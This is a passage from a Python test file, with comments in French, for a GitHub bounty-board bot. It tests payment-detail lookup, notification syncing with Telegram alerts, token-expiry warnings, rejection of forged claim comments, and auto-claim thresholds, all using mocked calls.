    monkeypatch.delenv("BINANCE_PAY_ID", raising=False)

    found = payments._private_payments()
    assert found == {"binance_uid": "123123123", "paypal": "paypal.me/ci"}
    block = payments.instructions(30, found)
    assert "123123123" in block
    assert "paypal.me/ci" in block


def test_private_payments_file_wins_over_env(monkeypatch, tmp_path):
    import payments

    priv = tmp_path / "payments-private.json"
    priv.write_text('{"binance_uid": "from-file"}')
    monkeypatch.setattr(payments, "PRIVATE_FILE", priv)
    monkeypatch.setenv("BINANCE_UID", "from-env")
    monkeypatch.setenv("PAYPAL", "paypal.me/env")
    monkeypatch.delenv("BINANCE_PAY_ID", raising=False)

    found = payments._private_payments()
    assert found == {"binance_uid": "from-file", "paypal": "paypal.me/env"}



def _notif_item(updated_at, number=55422, state="open", pull_request=None):
    item = {
        "id": 9001,
        "number": number,
        "repository_url": "https://api.github.com/repos/nodejs/node",
        "html_url": f"https://github.com/nodejs/node/issues/{number}",
        "updated_at": updated_at,
        "user": {"login": "someone"},
        "state": state,
        "comments_url": f"https://api.github.com/repos/nodejs/node/issues/{number}/comments",
    }
    if pull_request:
        item["pull_request"] = pull_request
    return item


def test_sync_notifications_bootstraps_then_alerts_new_comment(bot, monkeypatch):
    state = {}
    search = {"items": []}
    comments = []
    monkeypatch.setattr(bot.gh, "get_json", lambda url, headers=None, params=None: search)
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    sent = []
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)

    # premier passage : amorçage silencieux
    search["items"] = [_notif_item("2026-12-24T10:00:00Z")]
    comments[:] = [{"id": 100, "user": {"login": "61465"}, "body": "hello"}]
    assert bot.sync_notifications(state, owner="Bx1-dev") == 0
    assert sent == []
    assert state["threads"]["nodejs/node#55422"]["last_comment"] == 100

    # rien n'a bougé → rien
    assert bot.sync_notifications(state, owner="Bx1-dev") == 0

    # nouveau commentaire d'un tiers
    search["items"] = [_notif_item("2026-12-24T12:00:00Z")]
    comments[:] = [
        {"id": 101, "user": {"login": "61465"}, "body": "new answer"},
        {"id": 100, "user": {"login": "61465"}, "body": "hello"},
    ]
    assert bot.sync_notifications(state, owner="Bx1-dev") == 1
    assert "@61465" not in sent[0] and "61465" in sent[0]
    assert "nodejs/node#55422" in sent[0]


def test_sync_notifications_ignores_self_and_bot_comments(bot, monkeypatch):
    state = {"threads": {"nodejs/node#55422": {
        "updated_at": "2026-12-24T10:00:00Z", "state": "open", "last_comment": 100, "last_review": 0}}}
    search = {"items": [_notif_item("2026-12-24T12:00:00Z")]}
    comments = [
        {"id": 101, "user": {"login": "Bx1-dev"}, "body": "my own reply"},
        {"id": 102, "user": BOT_USER, "body": "bot noise"},
    ]
    monkeypatch.setattr(bot.gh, "get_json", lambda url, headers=None, params=None: search)
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    sent = []
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)

    assert bot.sync_notifications(state, owner="Bx1-dev") == 0
    assert sent == []
    assert state["threads"]["nodejs/node#55422"]["last_comment"] == 102


def test_sync_notifications_alerts_review_and_state_change(bot, monkeypatch):
    state = {"threads": {"nodejs/node#68580": {
        "updated_at": "2026-12-24T10:00:00Z", "state": "open", "last_comment": 100, "last_review": 0}}}
    search = {"items": [_notif_item("2026-12-24T15:00:00Z", number=68580, state="closed", pull_request={"url": "x"})]}

    def fake_get(url, params=None):
        if url.endswith("/reviews"):
            return [{"id": 55, "user": {"login": "mike"}, "state": "CHANGES_REQUESTED"}]
        return [{"id": 100, "user": {"login": "61465"}, "body": "old"}]

    monkeypatch.setattr(bot.gh, "get_json", lambda url, headers=None, params=None: search)
    monkeypatch.setattr(bot, "gh_get", fake_get)
    sent = []
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)

    assert bot.sync_notifications(state, owner="Bx1-dev") == 2
    assert any("review" in t and "mike" in t for t in sent)
    assert any("closed" in t for t in sent)


def test_sync_notifications_survives_search_failure(bot, monkeypatch):
    def boom(url, headers=None, params=None):
        raise requests.HTTPError("rate limited")

    monkeypatch.setattr(bot.gh, "get_json", boom)
    monkeypatch.setattr(bot.notify, "telegram", lambda text: True)
    assert bot.sync_notifications({}, owner="Bx1-dev") == 0


def test_sync_notifications_api_alerts_and_marks_read(bot, monkeypatch):
    monkeypatch.setattr(bot, "NOTIF_TOKEN", "ghp_test")
    items = [
        {
            "id": "tid1",
            "unread": True,
            "reason": "mention",
            "repository": {"full_name": "nodejs/node"},
            "subject": {"title": "Buffer bug", "url": "https://api.github.com/repos/nodejs/node/issues/55422"},
        },
        {
            "id": "tid2",
            "unread": True,
            "reason": "review_requested",
            "repository": {"full_name": "acme/app"},
            "subject": {"title": "Fix x", "url": "https://api.github.com/repos/acme/app/pulls/7"},
        },
    ]
    monkeypatch.setattr(bot.gh, "get_json", lambda url, headers=None, params=None: items)
    patched = []

    class R:
        status_code = 205

    monkeypatch.setattr(bot.requests, "patch", lambda url, headers=None, timeout=None: patched.append(url) or R())
    sent = []
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)

    assert bot.sync_notifications({}) == 2
    assert any("nodejs/node" in s and "mention" in s for s in sent)
    assert any("https://github.com/nodejs/node/issues/55422" in s for s in sent)
    assert any("https://github.com/acme/app/pull/7" in s for s in sent)
    assert len(patched) == 2
    assert any("threads/tid1" in u for u in patched)


def test_sync_notifications_api_survives_failure(bot, monkeypatch):
    monkeypatch.setattr(bot, "NOTIF_TOKEN", "ghp_test")

    def boom(url, headers=None, params=None):
        raise requests.HTTPError("403")

    monkeypatch.setattr(bot.gh, "get_json", boom)
    monkeypatch.setattr(bot.notify, "telegram", lambda text: True)
    assert bot.sync_notifications({}) == 0


def test_warn_token_expiry_alerts_once_per_day(bot, monkeypatch):
    from datetime import date

    monkeypatch.setattr(bot, "TOKEN_EXPIRY", "2027-01-24")
    sent = []
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)
    state = {}
    assert bot.warn_token_expiry(state, today=date(2027, 1, 20)) == 1
    assert "agent-bounty-board" in sent[0] and "Fine-grained tokens" in sent[0]
    assert bot.warn_token_expiry(state, today=date(2027, 1, 20)) == 0  # une seule par jour
    assert bot.warn_token_expiry(state, today=date(2027, 1, 21)) == 1
    assert bot.warn_token_expiry(state, today=date(2027, 1, 1)) == 0  # trop tôt
    assert bot.warn_token_expiry(state, today=date(2027, 2, 1)) == 0  # déjà expiré


def test_inbox_skips_workflow_failures(bot, monkeypatch):
    """Les échecs de workflow ne sont jamais relayés : notify_failure.py s'en charge, dédupliqué."""
    notifs = [
        {
            "id": "111",
            "unread": True,
            "reason": "ci_activity",
            "repository": {"full_name": "owner/board"},
            "subject": {"title": "Run failed: bounty-scan - main", "url": "https://api.github.com/repos/owner/board/actions/runs/1"},
        },
        {
            "id": "222",
            "unread": True,
            "reason": "mention",
            "repository": {"full_name": "owner/board"},
            "subject": {"title": "Un dev te mentionne", "url": "https://api.github.com/repos/owner/board/issues/7"},
        },
    ]
    monkeypatch.setattr(bot.gh, "get_json", lambda *a, **k: notifs)
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)
    patched = []
    ok = type("R", (), {"status_code": 200})()
    monkeypatch.setattr(bot.requests, "patch", lambda url, headers=None, timeout=None: patched.append(url) or ok)
    sent = []
    assert bot._sync_notifications_inbox({}) == 1
    assert len(sent) == 1 and "mention" in sent[0]
    assert len(patched) == 2  # les deux notifications sont acquittées


def test_inbox_does_not_repeat_when_patch_fails(bot, monkeypatch):
    """PATCH refusé → la notification reste non lue : on ne la ré-annonce pas au scan suivant."""
    notif = {
        "id": "333",
        "unread": True,
        "reason": "subscribed",
        "repository": {"full_name": "owner/board"},
        "subject": {"title": "Nouveau commentaire", "url": "https://api.github.com/repos/owner/board/issues/9"},
    }
    monkeypatch.setattr(bot.gh, "get_json", lambda *a, **k: [notif])
    monkeypatch.setattr(bot.notify, "telegram", lambda text: sent.append(text) or True)
    monkeypatch.setattr(
        bot.requests, "patch", lambda url, headers=None, timeout=None: type("R", (), {"status_code": 403})()
    )
    sent = []
    state = {}
    assert bot._sync_notifications_inbox(state) == 1
    assert bot._sync_notifications_inbox(state) == 0  # deuxième passage : silence
    assert len(sent) == 1


def test_sync_commissions_ignore_une_forge_par_un_tiers(bot, monkeypatch):
    """Un commentaire humain contenant « ✅ @x claimed this bounty » n'attribue pas la commission."""
    seen = {"1": {"board": 4, "amount": 3000.0}}
    comments = [
        {
            "body": "✅ **@pirate** claimed this bounty (PR #1).",
            "user": {"login": "iamGodofall"},
            "created_at": "2026-12-16T00:00:00Z",
        }
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    monkeypatch.setattr(bot, "gh_post", lambda *a, **k: None)

    bot.sync_commissions(seen)

    assert "commission_dev" not in seen["1"]
    assert "commission_status" not in seen["1"]


def test_sync_commissions_ignore_le_claim_du_proprietaire(bot, monkeypatch):
    """Le propriétaire du board ne se facture pas de commission."""
    seen = {"1": {"board": 4, "amount": 100.0}}
    comments = [
        {
            "body": "✅ **@owner** claimed this bounty (owner claim, no broker fee).",
            "user": {"login": "github-actions[bot]"},
            "created_at": "2026-12-16T00:00:00Z",
        }
    ]
    monkeypatch.setattr(bot, "gh_get", lambda url, params=None: comments)
    monkeypatch.setattr(bot, "gh_post", lambda *a, **k: None)

    bot.sync_commissions(seen)

    assert "commission_status" not in seen["1"]


def test_auto_claim_respecte_le_montant_minimum(bot, monkeypatch):
    monkeypatch.setitem(bot.CFG, "auto_claim", True)
    monkeypatch.setitem(bot.CFG, "auto_claim_min_amount", 100)
    monkeypatch.setitem(bot.CFG, "auto_claim_repos", ["a/b"])
    issue = {"repository_url": "https://api.github.com/repos/a/b", "number": 7, "labels": [], "assignee": None}
    monkeypatch.setattr(bot.gh, "post_json", lambda *a, **k: (_ for _ in ()).throw(AssertionError("comment")))
    assert bot.auto_claim(issue, 25) is False
